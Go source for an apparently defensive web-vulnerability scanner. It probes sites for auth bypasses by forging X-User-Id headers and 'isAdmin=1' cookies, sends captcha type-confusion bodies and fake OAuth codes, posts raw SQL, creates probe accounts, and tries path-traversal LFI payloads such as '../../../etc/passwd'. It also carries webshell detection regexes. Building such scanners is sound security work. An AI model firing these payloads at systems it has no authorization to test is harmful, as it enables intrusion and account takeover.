package scanner

import (
	"context"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"
)

// 逻辑漏洞深度规则集——逐条对照精卫云端 219 条 LLM 高危发现提炼补全。
// 全部只读或无害探测，证明存在性即可，不做破坏性操作。
//
// 云端原型对照：
//   identity_forgery      #1461/1462/1521/1325 伪造 X-User-Id/X-Tenant-Id/PKUser/users Cookie
//   captcha_type_confusion#1313 code={} 对象绕过验证码
//   captcha_client_cookie #1904 客户端自设 verifycode Cookie 弱比较
//   static_cookie_bypass  #1788 401 响应下发有效静态 Cookie
//   open_registration     #1569/1682 开放注册即获全部数据
//   oauth_callback_bypass #1110/1133/1134/1570 OAuth code/state 未校验
//   unauthorized_sql_iface#1674/1680/1471/1481 /db/sql、JimuReport loadTableData
//   object_storage_anon   #998/1001/1376/1468/1691 OSS/MinIO/S3/Nexus 匿名读
//   soap_service_exposure #965/1721 XFire/CXF/KiSWebService WSDL 匿名
//   actuator_exposure     #1509/1787 Spring Boot Actuator / 监控面板
//   directory_listing     #1302/1483/923 IIS/Apache 目录浏览 / KindEditor file_manager
//   runtime_log_disclosure#1383/1388/1544/1472 ThinkPHP 运行日志 / 错误回溯 / 文件操作日志
//   source_code_disclosure#892/925/1549/1677 PHP/JS 源码当静态下载 / 登录页明文连接串
//   seo_spam_defacement   #900/1375 隐藏暗链 / 混淆外链脚本
//   webshell_backdoor     #945/952 上传目录可读图片马 / 一句话后门
//   password_change_no_old#1325/1338 改密无旧密码校验
//   arbitrary_account_create #1459/1463/1854 未认证创建管理员
//   unauthorized_write    #897/949/1551/1865 写接口缺鉴权（无害探针证明，不真实写）
//   local_file_inclusion  #940/988/1182 ThinkPHP lang 参数文件包含

const (
	LogicIdentityForge   = "identity_forgery"
	LogicCaptchaType     = "captcha_type_confusion"
	LogicCaptchaCookie   = "captcha_client_cookie"
	LogicStaticCookie    = "static_cookie_bypass"
	LogicOpenRegister    = "open_registration"
	LogicOAuthBypass     = "oauth_callback_bypass"
	LogicSQLInterface    = "unauthorized_sql_interface"
	LogicObjectStorage   = "object_storage_anonymous"
	LogicSOAP            = "soap_service_exposure"
	LogicActuator        = "actuator_exposure"
	LogicDirListing      = "directory_listing"
	LogicRuntimeLog      = "runtime_log_disclosure"
	LogicSourceLeak      = "source_code_disclosure"
	LogicDefacement      = "seo_spam_defacement"
	LogicWebshell        = "webshell_backdoor"
	LogicPwdChangeNoOld  = "password_change_no_old"
	LogicAccountCreate   = "arbitrary_account_creation"
	LogicUnauthWrite     = "unauthorized_write"
	LogicLFI             = "local_file_inclusion"
)

// ---- 身份请求头/Cookie 伪造 ----
var logicIdentityHeaders = []struct{ k, v string }{
	{"X-User-Id", "1"}, {"X-Tenant-Id", "1"}, {"X-Forwarded-User", "admin"},
	{"X-Original-URL", "/admin"}, {"X-Remote-User", "admin"}, {"X-Auth-Token", "admin"},
}

// ProbeIdentityForge 对 401/403 端点伪造身份头/Cookie，若变 200+数据 → 身份伪造绕过。
func ProbeIdentityForge(ctx context.Context, client *DeepClient, ep LogicEndpoint, base DeepResponse, opts LogicOptions) (LogicFinding, bool) {
	if base.StatusCode != http.StatusUnauthorized && base.StatusCode != http.StatusForbidden {
		return LogicFinding{}, false
	}
	// 逐个身份头试探
	for _, h := range logicIdentityHeaders {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		req := DeepRequest{Method: "GET", URL: ep.URL, Timeout: opts.Timeout, Headers: map[string]string{h.k: h.v}}
		resp := client.Do(ctx, req)
		if resp.StatusCode == http.StatusOK && looksLikeData(resp) {
			return LogicFinding{
				Kind: LogicIdentityForge, URL: ep.URL, Method: "GET",
				Title: "请求头伪造身份绕过认证",
				Detail: "原请求 " + itoaStatus(base.StatusCode) + "，仅添加 " + h.k + ": " + h.v + " 即返回 200 并拿到数据，身份完全由客户端可控请求头决定。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(req), Response: formatLogicResponse(resp), BaselineResponse: formatLogicResponse(base),
			}, true
		}
	}
	// 明文可伪造 Cookie（users=id=1&roleid=4 / PKUser 等）
	for _, ck := range []string{"users=id=1&name=admin&username=admin&roleid=4&qx=1", "PKUser=admin", "user=admin", "role=admin", "isAdmin=1"} {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		req := DeepRequest{Method: "GET", URL: ep.URL, Timeout: opts.Timeout, Cookies: []string{ck}}
		resp := client.Do(ctx, req)
		if resp.StatusCode == http.StatusOK && looksLikeData(resp) {
			return LogicFinding{
				Kind: LogicIdentityForge, URL: ep.URL, Method: "GET",
				Title: "明文 Cookie 伪造身份绕过认证",
				Detail: "原请求 " + itoaStatus(base.StatusCode) + "，伪造 Cookie（" + ck + "）即返回 200 并拿到数据，会话凭据明文无签名可伪造。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(req), Response: formatLogicResponse(resp), BaselineResponse: formatLogicResponse(base),
			}, true
		}
	}
	return LogicFinding{}, false
}

func itoaStatus(n int) string { return strconv.Itoa(n) }

// ---- 验证码类型混淆（code={} / [] / null）----
func ProbeCaptchaTypeConfusion(ctx context.Context, client *DeepClient, loginURL string, opts LogicOptions) (LogicFinding, bool) {
	if !logicAuthPath.MatchString(loginURL) {
		return LogicFinding{}, false
	}
	// JSON body code 传对象/数组，绕过类型判断
	for _, body := range []string{
		`{"phone":"13800138000","code":{}}`,
		`{"phone":"13800138000","code":[]}`,
		`{"username":"admin","password":"x","code":{}}`,
		`{"username":"admin","password":"x","captcha":{}}`,
	} {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		req := DeepRequest{Method: "POST", URL: loginURL, Body: body, BodyType: "json", Timeout: opts.Timeout}
		resp := client.Do(ctx, req)
		rb := decodeUnicode(resp.Body)
		if resp.StatusCode == http.StatusOK &&
			(regexp.MustCompile(`(?i)("success"\s*:\s*true|"token"\s*:|"code"\s*:\s*(0|200)|登录成功|access_token)`).MatchString(rb) || resp.Headers.Get("Set-Cookie") != "") &&
			!rePassWrong.MatchString(rb) && !regexp.MustCompile(`(?i)(验证码|captcha)`).MatchString(rb) {
			return LogicFinding{
				Kind: LogicCaptchaType, URL: loginURL, Method: "POST",
				Title: "验证码类型混淆绕过",
				Detail: "验证码字段传对象/数组（code={}）绕过服务端类型校验，直接登录成功并签发会话/令牌。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(req), Response: formatLogicResponse(resp),
			}, true
		}
	}
	return LogicFinding{}, false
}

// ---- 验证码客户端 Cookie 自设弱比较 ----
func ProbeCaptchaClientCookie(ctx context.Context, client *DeepClient, submitURL string, opts LogicOptions) (LogicFinding, bool) {
	// POST 表单 verifycode 与自设同名 Cookie 相等即通过
	req := DeepRequest{Method: "POST", URL: submitURL, Body: "verifycode=BYPASS1&content=jwprobe", BodyType: "form",
		Cookies: []string{"verifycode=BYPASS1"}, Timeout: opts.Timeout}
	resp := client.Do(ctx, req)
	// 成功标志：下发计数 Cookie 或成功提示，且无验证码错误
	if regexp.MustCompile(`(?i)(验证码错误|验证码不正确|captcha)`).MatchString(decodeUnicode(resp.Body)) {
		return LogicFinding{}, false
	}
	if resp.Headers.Get("Set-Cookie") != "" || regexp.MustCompile(`(?i)(成功|success|count=)`).MatchString(resp.Body+resp.Headers.Get("Set-Cookie")) {
		return LogicFinding{
			Kind: LogicCaptchaCookie, URL: submitURL, Method: "POST",
			Title: "验证码客户端 Cookie 自设绕过",
			Detail: "服务端仅比较 POST verifycode 与 Cookie verifycode 是否相等，客户端自设同名 Cookie 即可无图通过人机校验。",
			Severity: "medium", StatusCode: resp.StatusCode,
			Request: formatLogicRequest(req), Response: formatLogicResponse(resp),
		}, true
	}
	return LogicFinding{}, false
}

// ---- 401 下发有效静态 Cookie ----
func ProbeStaticCookieBypass(ctx context.Context, client *DeepClient, ep LogicEndpoint, base DeepResponse, opts LogicOptions) (LogicFinding, bool) {
	if base.StatusCode != http.StatusUnauthorized {
		return LogicFinding{}, false
	}
	sc := base.Headers.Get("Set-Cookie")
	if sc == "" {
		return LogicFinding{}, false
	}
	// 提取 cookie 名值回放
	ck := strings.SplitN(sc, ";", 2)[0]
	req := DeepRequest{Method: "GET", URL: ep.URL, Timeout: opts.Timeout, Cookies: []string{ck}}
	resp := client.Do(ctx, req)
	if resp.StatusCode == http.StatusOK && (looksLikeData(resp) || len(resp.Body) > 500) {
		return LogicFinding{
			Kind: LogicStaticCookie, URL: ep.URL, Method: "GET",
			Title: "401 响应下发有效静态 Cookie 绕过认证",
			Detail: "认证网关在 401 响应中下发 Cookie（" + ck + "），回放该 Cookie 即绕过 Basic 认证访问受保护内容。",
			Severity: "high", StatusCode: resp.StatusCode,
			Request: formatLogicRequest(req), Response: formatLogicResponse(resp), BaselineResponse: formatLogicResponse(base),
		}, true
	}
	return LogicFinding{}, false
}

// ---- 开放注册越权 ----
func ProbeOpenRegistration(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) (LogicFinding, bool) {
	for _, path := range []string{"/api/auth/register", "/register", "/api/register", "/signup", "/api/signup"} {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		u := origin + path
		body := `{"username":"jw_probe_reg","password":"JwProbe#2026","email":"jwprobe@example.invalid","display_name":"jwprobe"}`
		req := DeepRequest{Method: "POST", URL: u, Body: body, BodyType: "json", Timeout: opts.Timeout}
		resp := client.Do(ctx, req)
		rb := decodeUnicode(resp.Body)
		if resp.StatusCode == http.StatusOK &&
			regexp.MustCompile(`(?i)("token"\s*:|"success"\s*:\s*true|"code"\s*:\s*(0|200)|注册成功|access_token|"id"\s*:)`).MatchString(rb) &&
			!regexp.MustCompile(`(?i)(邀请|invite|验证码|captcha|已存在|exist)`).MatchString(rb) {
			return LogicFinding{
				Kind: LogicOpenRegister, URL: u, Method: "POST",
				Title: "开放注册导致越权访问",
				Detail: "注册接口无邀请/验证即下发会话/令牌，任意注册用户可访问业务数据，缺乏角色/归属访问控制。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(req), Response: formatLogicResponse(resp),
			}, true
		}
	}
	return LogicFinding{}, false
}

// ---- 未授权创建账号（管理侧 addUser/createUser 无鉴权，区别于自助注册）----
// ProbeAccountCreate 对用户管理创建接口无凭据 POST 一个无害探针账号，成功即判高危。
// 只创建带 jw_probe 标记的测试账号证明缺鉴权，不做任何破坏/提权操作。
func ProbeAccountCreate(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) (LogicFinding, bool) {
	for _, path := range []string{"/api/system/addUser", "/admin/Users/add.aspx", "/api/user/add", "/api/admin/user/create", "/system/user/add"} {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		u := origin + path
		body := `{"username":"jw_probe_acct","password":"JwProbe#2026","realname":"jwprobe","role":"user"}`
		req := DeepRequest{Method: "POST", URL: u, Body: body, BodyType: "json", Timeout: opts.Timeout}
		resp := client.Do(ctx, req)
		rb := decodeUnicode(resp.Body)
		if resp.StatusCode == http.StatusOK &&
			regexp.MustCompile(`(?i)("success"\s*:\s*true|"code"\s*:\s*(0|200)|创建成功|添加成功|"id"\s*:|操作成功)`).MatchString(rb) &&
			!regexp.MustCompile(`(?i)(unauthorized|forbidden|请先登录|未授权|无权限|permission|login)`).MatchString(rb) {
			return LogicFinding{
				Kind: LogicAccountCreate, URL: u, Method: "POST",
				Title: "未授权创建账号",
				Detail: "用户管理创建接口无鉴权即可创建账号（探针账号 jw_probe_acct），攻击者可批量植入账号进而接管业务。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(req), Response: formatLogicResponse(resp),
			}, true
		}
	}
	return LogicFinding{}, false
}

// ---- OAuth 回调 code/state 未校验 ----
func ProbeOAuthCallback(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) (LogicFinding, bool) {
	for _, path := range []string{"/login.php?connect_type=qq&code=jwprobe123", "/oauth/callback?code=jwprobe123",
		"/api/auth/callback/credentials", "/login/oauth2/code?code=jwprobe123"} {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		u := origin + path
		req := DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout}
		resp := client.Do(ctx, req)
		// 伪造 code 仍下发认证会话 Cookie
		sc := resp.Headers.Get("Set-Cookie")
		if resp.StatusCode == http.StatusOK && sc != "" &&
			regexp.MustCompile(`(?i)(USER|userid|session|token|cnUSERID|PHPSESSID|JSESSIONID)`).MatchString(sc) &&
			!regexp.MustCompile(`(?i)(error|invalid|失败)`).MatchString(decodeUnicode(resp.Body)) {
			return LogicFinding{
				Kind: LogicOAuthBypass, URL: u, Method: "GET",
				Title: "OAuth 回调未校验 code/state",
				Detail: "任意伪造 code 即下发真实已认证会话 Cookie，OAuth 回调不校验 code/state，可接管既有账号。",
				Severity: "critical", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(req), Response: formatLogicResponse(resp),
			}, true
		}
	}
	return LogicFinding{}, false
}

// ---- 未授权 SQL 执行接口（仅 SELECT 1 无害证明）----
var logicSQLIfacePaths = []string{"/db/sql", "/erp/jmreport/loadTableData", "/erp/jmreport/queryFieldBySql",
	"/jmreport/loadTableData", "/api/sql", "/sql", "/idfile/list"}

func ProbeSQLInterface(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	for _, p := range logicSQLIfacePaths {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		var req DeepRequest
		if strings.Contains(p, "jmreport") {
			req = DeepRequest{Method: "POST", URL: u, Body: `{"sql":"select 1 as a","pageNo":1,"pageSize":10}`, BodyType: "json", Timeout: opts.Timeout}
		} else if strings.Contains(p, "idfile") {
			req = DeepRequest{Method: "POST", URL: u, Body: "1=1", BodyType: "raw", Headers: map[string]string{"Content-Type": "text/plain"}, Timeout: opts.Timeout}
		} else {
			req = DeepRequest{Method: "POST", URL: u, Body: "select 1 as a", BodyType: "raw", Headers: map[string]string{"Content-Type": "text/plain"}, Timeout: opts.Timeout}
		}
		resp := client.Do(ctx, req)
		rb := decodeUnicode(resp.Body)
		// 执行成功的标志：返回结果集/记录，且无鉴权拒绝
		if resp.StatusCode == http.StatusOK &&
			regexp.MustCompile(`(?i)("records"\s*:|"result"\s*:|"a"\s*:\s*1|"total"\s*:|success"\s*:\s*true|\[\[|"data"\s*:\s*\[)`).MatchString(rb) &&
			!regexp.MustCompile(`(?i)(unauthorized|未授权|请先登录|token|401|403)`).MatchString(rb) {
			out = append(out, LogicFinding{
				Kind: LogicSQLInterface, URL: u, Method: "POST",
				Title: "未授权任意 SQL 执行接口",
				Detail: "接口接受调用方原始 SQL 并无鉴权执行（select 1 回显结果集），可读取任意库表数据。仅用 select 1 无害证明，未取数。",
				Severity: "critical", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(req), Response: formatLogicResponse(resp),
			})
		}
	}
	return out
}

// ---- 对象存储匿名访问 ----
func ProbeObjectStorage(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	// S3/OSS/MinIO 桶列举
	for _, q := range []string{"/?delimiter=/&max-keys=100", "/?list-type=2&max-keys=100"} {
		if ctx.Err() != nil {
			break
		}
		u := origin + q
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
		if resp.StatusCode == http.StatusOK &&
			regexp.MustCompile(`(?i)(ListBucketResult|<Contents>|<Key>|<CommonPrefixes>|ListAllMyBucketsResult)`).MatchString(resp.Body) {
			out = append(out, LogicFinding{
				Kind: LogicObjectStorage, URL: u, Method: "GET",
				Title: "对象存储桶匿名可列举",
				Detail: "S3/OSS/MinIO 桶允许匿名 ListBucket，泄露桶名与对象目录，可进一步匿名下载业务附件。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
			})
			break
		}
	}
	// Nexus 匿名仓库
	u := origin + "/service/rest/v1/repositories"
	resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
	if resp.StatusCode == http.StatusOK && regexp.MustCompile(`(?i)("name"\s*:|"format"\s*:|nexus|repository)`).MatchString(resp.Body) && strings.Contains(resp.Headers.Get("Server"), "Nexus") {
		out = append(out, LogicFinding{
			Kind: LogicObjectStorage, URL: u, Method: "GET",
			Title: "Nexus 制品仓库匿名可读",
			Detail: "Nexus 仓库列表匿名可读，私有制品/源码包可被匿名批量导出。",
			Severity: "high", StatusCode: resp.StatusCode,
			Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
		})
	}
	return out
}

// ---- SOAP 服务未授权 ----
func ProbeSOAP(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	for _, p := range []string{"/services/HrService?wsdl", "/KiSWebService.asmx?wsdl", "/services?wsdl",
		"/ws?wsdl", "/soap?wsdl", "/Service.asmx?wsdl"} {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
		if resp.StatusCode == http.StatusOK &&
			regexp.MustCompile(`(?i)(wsdl:definitions|<definitions|<wsdl:|soap:address|<service|<portType)`).MatchString(resp.Body) {
			out = append(out, LogicFinding{
				Kind: LogicSOAP, URL: u, Method: "GET",
				Title: "SOAP/WebService 服务匿名暴露",
				Detail: "SOAP 服务 WSDL 匿名可读，内部业务写操作/DB 查询接口契约暴露，可匿名调用。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
			})
			break
		}
	}
	return out
}

// ---- Actuator / 监控端点 ----
var logicActuatorPaths = []string{"/actuator/env", "/actuator/health", "/actuator/configprops", "/actuator/mappings",
	"/env", "/api/machines", "/api/overview", "/monitor/server", "/prod-api/monitor/server", "/druid/index.html"}

func ProbeActuator(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	for _, p := range logicActuatorPaths {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
		rb := decodeUnicode(resp.Body)
		if resp.StatusCode == http.StatusOK &&
			regexp.MustCompile(`(?i)(activeProfiles|propertySources|"status"\s*:\s*"UP"|configprops|"beans"|processes|"disks"|druid|spring\.datasource|jdbc|password)`).MatchString(rb) {
			out = append(out, LogicFinding{
				Kind: LogicActuator, URL: u, Method: "GET",
				Title: "Actuator/监控端点未授权暴露",
				Detail: "Spring Boot Actuator 或运维监控端点匿名可读，泄露配置/凭据/主机/进程/数据源等敏感运维信息。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
			})
		}
	}
	return out
}

// ---- 目录浏览 ----
func ProbeDirListing(ctx context.Context, client *DeepClient, ep LogicEndpoint, opts LogicOptions) (LogicFinding, bool) {
	u, err := url.Parse(ep.URL)
	if err != nil {
		return LogicFinding{}, false
	}
	// 对目录路径试探
	dir := u.Path
	if !strings.HasSuffix(dir, "/") {
		dir += "/"
	}
	du := *u
	du.Path = dir
	du.RawQuery = ""
	resp := client.Do(ctx, DeepRequest{Method: "GET", URL: du.String(), Timeout: opts.Timeout})
	if resp.StatusCode == http.StatusOK &&
		regexp.MustCompile(`(?i)(Index of /|<title>.*- /|Directory listing|\[To Parent Directory\]|<pre>.*<A HREF|parent directory)`).MatchString(resp.Body) {
		return LogicFinding{
			Kind: LogicDirListing, URL: du.String(), Method: "GET",
			Title: "目录浏览启用",
			Detail: "Web 服务器目录浏览启用，匿名可列举目录内全部文件名/大小/时间，暴露后台模块与敏感文件。",
			Severity: "medium", StatusCode: resp.StatusCode,
			Request: formatLogicRequest(DeepRequest{Method: "GET", URL: du.String()}), Response: formatLogicResponse(resp),
		}, true
	}
	return LogicFinding{}, false
}

// ---- 运行日志/错误日志泄露 ----
func ProbeRuntimeLog(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	paths := []string{"/data/runtime/Logs/Home/", "/data/mysql_error_trace.inc", "/runtime/log/",
		"/api/SystemFile/GetLogFiles", "/data/runtime/Logs/"}
	for _, p := range paths {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		var resp DeepResponse
		if strings.Contains(p, "GetLogFiles") {
			resp = client.Do(ctx, DeepRequest{Method: "POST", URL: u, Body: `{"pageIndex":1,"pageSize":1}`, BodyType: "json", Timeout: opts.Timeout})
		} else {
			resp = client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
		}
		rb := decodeUnicode(resp.Body)
		if resp.StatusCode == http.StatusOK &&
			regexp.MustCompile(`(?i)(SQL:|SHOW COLUMNS|SELECT .* FROM|Error:|数据库|NOTIC:|RootPath|FileName|mysql_error|runtime|操作日志|RowGuid)`).MatchString(rb) {
			out = append(out, LogicFinding{
				Kind: LogicRuntimeLog, URL: u, Method: "GET",
				Title: "运行/错误日志未授权泄露",
				Detail: "运行日志/SQL 错误回溯/文件操作日志匿名可读，泄露内部库表结构/查询语句/绝对路径/内网 IP。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
			})
			break
		}
	}
	return out
}

// ---- 源码/连接串泄露 ----
var reSourceCode = regexp.MustCompile(`(?i)(<\?php\s|<\?=\s|require_once\s*\(|\$con\s*=\s*new\s+mysqli|createUser\(|module\.exports|const\s+\w+\s*=\s*require\()`)
var reConnString = regexp.MustCompile(`(?i)(server\s*=\s*[\d.]+.*(UID|user id|password|PWD)\s*=|Data Source=.*Password=|jdbc:(mysql|oracle|sqlserver)://|connectionString\s*=)`)

func DetectSourceOrConnLeak(resp DeepResponse) (string, bool) {
	if resp.StatusCode != 200 {
		return "", false
	}
	body := resp.Body
	ct := strings.ToLower(resp.Headers.Get("Content-Type"))
	// 源码当静态下载（octet-stream 或 text/plain 含 PHP/JS 源码）
	if (strings.Contains(ct, "octet-stream") || strings.Contains(ct, "text/plain")) && reSourceCode.MatchString(body) {
		return "服务端源码（PHP/JS）被当静态文件下载，泄露业务逻辑与硬编码凭据", true
	}
	// 页面/响应明文泄露数据库连接串
	if reConnString.MatchString(body) {
		return "响应明文泄露数据库连接串（账号/口令/内网地址）", true
	}
	return "", false
}

// ---- 暗链/内容篡改 ----
var reHiddenSpam = regexp.MustCompile(`(?i)(overflow\s*:\s*hidden[^>]*height\s*:\s*[01]px|display\s*:\s*none[^>]*>.*<a\s+href|String\.fromCharCode\(\d+,\d+,\d+|<noscript><title>|document\.write\(xt\))`)

func DetectDefacement(resp DeepResponse) (string, bool) {
	if resp.StatusCode != 200 {
		return "", false
	}
	body := resp.Body
	if reHiddenSpam.MatchString(body) {
		return "页面被植入隐藏暗链/混淆外链脚本（SEO 垃圾/内容篡改）", true
	}
	// </html> 之后仍有内容（注入尾部）
	if i := strings.LastIndex(strings.ToLower(body), "</html>"); i >= 0 && i < len(body)-20 {
		tail := body[i+7:]
		if regexp.MustCompile(`(?i)(<a\s+href|<script|<div)`).MatchString(tail) {
			return "</html> 之后被注入额外链接/脚本（内容篡改）", true
		}
	}
	return "", false
}

// ---- Webshell 后门可读 ----
var reWebshell = regexp.MustCompile(`(?i)(@eval\s*\(\s*\$_(POST|GET|REQUEST)|@preg_replace\s*\(.*/e|base64_decode\s*\(\s*\$_(POST|GET)|assert\s*\(\s*\$_(POST|GET)|\$_(POST|GET)\[.*\]\s*\)\s*;?\s*\?>|Runtime\.getRuntime\(\)\.exec|ProcessBuilder|<%\s*eval|execute\s*\(\s*request)`)

func DetectWebshell(resp DeepResponse) (string, bool) {
	if resp.StatusCode != 200 {
		return "", false
	}
	if reWebshell.MatchString(resp.Body) {
		return "上传目录存在可匿名读取的 Webshell 后门文件（一句话/图片马源码）", true
	}
	return "", false
}

// ---- 改密无旧密码校验（只读表单检查，不实际改密）----
func ProbePwdChangeNoOld(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) (LogicFinding, bool) {
	for _, p := range []string{"/admin/Users/updatePwd.aspx", "/admin/updatePwd", "/api/user/updatePwd", "/admin/password"} {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		u := origin + p
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
		if resp.StatusCode != http.StatusOK {
			continue
		}
		body := strings.ToLower(resp.Body)
		// 含新密码字段但无旧密码字段
		hasNew := regexp.MustCompile(`(txtpwd_new|txtnewpwd|newpassword|new_password|txtPwd_New|password_new)`).MatchString(body)
		hasOld := regexp.MustCompile(`(oldpwd|old_password|oldpassword|txtpwd_old|原密码|旧密码)`).MatchString(body)
		// 改密表单含 password 字段会被通用登录启发式误判，这里只用登录/拒绝专属标记排除，
		// 已确认含新密码字段（hasNew）即说明是改密页而非登录页。
		isLoginOrDeny := regexp.MustCompile(`(?i)(login|signin|sign-in|登录|登陆|access denied|forbidden|未授权|请先登录|会话失效|unauthorized)`).MatchString(body)
		if hasNew && !hasOld && !isLoginOrDeny {
			return LogicFinding{
				Kind: LogicPwdChangeNoOld, URL: u, Method: "GET",
				Title: "改密接口无旧密码校验",
				Detail: "改密页面含新密码字段但无旧密码字段，且匿名可达，可未授权改密接管账号（仅检查表单，未实际改密）。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
			}, true
		}
	}
	return LogicFinding{}, false
}

// ---- 任意账号创建 / 未授权写接口（无害探针证明缺鉴权，不真实写）----
func ProbeUnauthWrite(ctx context.Context, client *DeepClient, ep LogicEndpoint, base DeepResponse, opts LogicOptions) (LogicFinding, bool) {
	// 只对写语义端点（save/add/update/create/delete/remove/edit 及常见 CRUD 资源）且基线非鉴权拒绝
	if !regexp.MustCompile(`(?i)(/save|/add|/update|/create|/delete|/remove|/edit|/new|/set|/write|/modify|/operation|/agent|/article|/record|/product|/order|/config|/menu|/link|/user|/workshop|/device)`).MatchString(ep.URL) {
		return LogicFinding{}, false
	}
	if base.StatusCode == http.StatusUnauthorized || base.StatusCode == http.StatusForbidden {
		return LogicFinding{}, false // 有鉴权，不算未授权写
	}
	// 用空/非法 body 触发业务校验错误（证明缺鉴权直达业务层），不提交合法负载避免真实写入
	req := DeepRequest{Method: "POST", URL: ep.URL, Body: "{}", BodyType: "json", Timeout: opts.Timeout}
	resp := client.Do(ctx, req)
	rb := decodeUnicode(resp.Body)
	// 业务错误（非 401/403）证明无鉴权直达业务层
	if resp.StatusCode == http.StatusOK &&
		regexp.MustCompile(`(?i)(isok|保存成功|添加成功|操作成功|"code"\s*:\s*(0|200|500)|success|不能为空|转换|出错|异常|varchar|参数)`).MatchString(rb) &&
		!regexp.MustCompile(`(?i)(unauthorized|未授权|请先登录|token失效|401|403)`).MatchString(rb) {
		return LogicFinding{
			Kind: LogicUnauthWrite, URL: ep.URL, Method: "POST",
			Title: "写接口缺失鉴权",
			Detail: "写接口（save/add/update/delete）匿名可达并直达业务层（空负载触发业务校验而非鉴权拒绝），可未授权篡改/新增/删除数据。仅用空负载证明缺鉴权，未真实写入。",
			Severity: "high", StatusCode: resp.StatusCode,
			Request: formatLogicRequest(req), Response: formatLogicResponse(resp),
		}, true
	}
	return LogicFinding{}, false
}

// ---- 本地文件包含（LFI，只读无害文件）----
func ProbeLFI(ctx context.Context, client *DeepClient, ep LogicEndpoint, opts LogicOptions) (LogicFinding, bool) {
	u, err := url.Parse(ep.URL)
	if err != nil {
		return LogicFinding{}, false
	}
	q := u.Query()
	langKey := ""
	for _, k := range []string{"l", "lang", "lang_val", "file", "page", "template"} {
		if q.Get(k) != "" || regexp.MustCompile(`(?i)(lang|file|page|template)`).MatchString(k) {
			langKey = k
			break
		}
	}
	if langKey == "" {
		return LogicFinding{}, false
	}
	for _, payload := range []string{"../../../../windows/win.ini", "../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd"} {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		nq := url.Values{}
		for k, v := range q {
			nq[k] = v
		}
		nq.Set(langKey, payload)
		nu := *u
		nu.RawQuery = nq.Encode()
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: nu.String(), Timeout: opts.Timeout})
		rb := decodeUnicode(resp.Body)
		// 包含执行的证据：win.ini 内容 / passwd 内容 / 文件包含报错泄露路径
		if regexp.MustCompile(`(?i)(\[fonts\]|\[extensions\]|root:.*:0:0:|for inclusion|include\(|failed to open stream|open_basedir)`).MatchString(rb) &&
			(resp.StatusCode == 200 || resp.StatusCode == 500) {
			return LogicFinding{
				Kind: LogicLFI, URL: nu.String(), Method: "GET",
				Title: "本地文件包含（LFI）",
				Detail: "语言/文件参数未过滤被拼入 include，可包含任意本地文件（win.ini/passwd 或报错泄露路径），可升级为代码执行。仅只读证明。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "GET", URL: nu.String()}), Response: formatLogicResponse(resp),
			}, true
		}
	}
	return LogicFinding{}, false
}
